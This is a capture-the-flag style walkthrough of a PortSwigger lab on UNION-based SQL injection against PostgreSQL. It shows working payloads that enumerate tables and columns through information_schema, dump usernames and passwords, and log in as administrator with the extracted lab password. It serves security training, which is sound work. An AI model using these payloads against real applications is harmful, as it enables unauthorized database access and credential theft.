SQL injection attack, listing the database contents on non-Oracle databases 

# PortSwigger Lab: SQL Injection Attack – Listing Database Contents on Non-Oracle Databases (PostgreSQL)

## Objective

Exploit a UNION-based SQL Injection vulnerability in the product category filter to:

* Identify the database type.
* Enumerate database tables.
* Identify the user table.
* Retrieve usernames and passwords.
* Log in as the `administrator` user.

---

# Lab Information

* **Lab Type:** UNION-Based SQL Injection
* **Database:** PostgreSQL 12.22
* **Injection Point:** Product Category Filter
* **Technique:** UNION SELECT

---

# Step 1 – Determine the Number of Columns

The first step is to identify how many columns are returned by the original SQL query.

### Payloads

```sql
' ORDER BY 1--
```

```sql
' ORDER BY 2--
```

```sql
' ORDER BY 3--
```

Increase the column number until an error occurs.

### Observation

* `ORDER BY 1` → Success
* `ORDER BY 2` → Success
* `ORDER BY 3` → Error

**Conclusion:** The original query contains **2 columns**.

---

# Step 2 – Identify Which Columns Accept Text

After determining the number of columns, identify which columns can display string values.

### Payload

```sql
' UNION SELECT NULL,NULL--
```

Then test each column:

```sql
' UNION SELECT 'a',NULL--
```

```sql
' UNION SELECT NULL,'a'--
```

### Observation

The application displayed text successfully, confirming which column(s) accepted string values.

---

# Step 3 – Identify the Database Type

Use the PostgreSQL version function.

### Payload

```sql
' UNION SELECT version(),NULL--
```

### Output

```text
PostgreSQL 12.22 (Ubuntu 12.22-0ubuntu0.20.04.4)
```

### Conclusion

The backend database is **PostgreSQL**.

---

# Step 4 – Enumerate Database Tables

PostgreSQL stores metadata inside `information_schema.tables`.

### Payload

```sql
' UNION SELECT table_name,NULL
FROM information_schema.tables
WHERE table_schema='public'--
```

### Result

Among the listed tables, the following application table was discovered:

```text
users_wszijz
```

---

# Step 5 – Enumerate Columns

Next, identify the column names within the discovered user table.

### Payload

```sql
' UNION SELECT column_name,NULL
FROM information_schema.columns
WHERE table_name='users_wszijz'--
```

### Result

```text
username_vkinjk
password_ixrxhb
```

---

# Step 6 – Extract Credentials

After identifying the username and password columns, retrieve their contents.

### Payload

```sql
' UNION SELECT username_vkinjk,password_ixrxhb
FROM users_wszijz--
```

### Output

```text
administrator    9a7urjv59qvf69f80uwf
wiener           <password>
carlos           <password>
```

---

# Step 7 – Login

Use the extracted administrator credentials.

**Username**

```text
administrator
```

**Password**

```text
9a7urjv59qvf69f80uwf
```

Login to the application using these credentials to complete the lab.

---

# Methodology Summary

```text
1. Identify number of columns
          │
          ▼
2. Identify text columns
          │
          ▼
3. Identify database version
          │
          ▼
4. Enumerate tables
          │
          ▼
5. Identify user table
          │
          ▼
6. Enumerate columns
          │
          ▼
7. Dump usernames and passwords
          │
          ▼
8. Login as administrator
```

---

# PostgreSQL Queries Used

## Identify Version

```sql
version()
```

---

## List Tables

```sql
SELECT table_name
FROM information_schema.tables
WHERE table_schema='public';
```

---

## List Columns

```sql
SELECT column_name
FROM information_schema.columns
WHERE table_name='users_wszijz';
```

---

## Retrieve Data

```sql
SELECT username_vkinjk,password_ixrxhb
FROM users_wszijz;
```

---

# Important PostgreSQL Metadata Tables

| Purpose          | Query                                                                               |
| ---------------- | ----------------------------------------------------------------------------------- |
| Database Version | `SELECT version();`                                                                 |
| List Tables      | `SELECT table_name FROM information_schema.tables WHERE table_schema='public';`     |
| List Columns     | `SELECT column_name FROM information_schema.columns WHERE table_name='table_name';` |

---

# Key Takeaways

* Use `ORDER BY` to determine the number of columns.
* Use `UNION SELECT` to identify columns that accept text.
* PostgreSQL version information can be obtained using `version()`.
* Database metadata is available through the `information_schema`.
* Enumerate tables first, then columns, before extracting data.
* Always ensure the number and data types of columns in the `UNION SELECT` match the original query.

---

# Disclaimer

This walkthrough is intended **only for authorized security training environments**, such as the PortSwigger Web Security Academy lab. These techniques should only be used on systems where you have explicit permission to perform security testing.
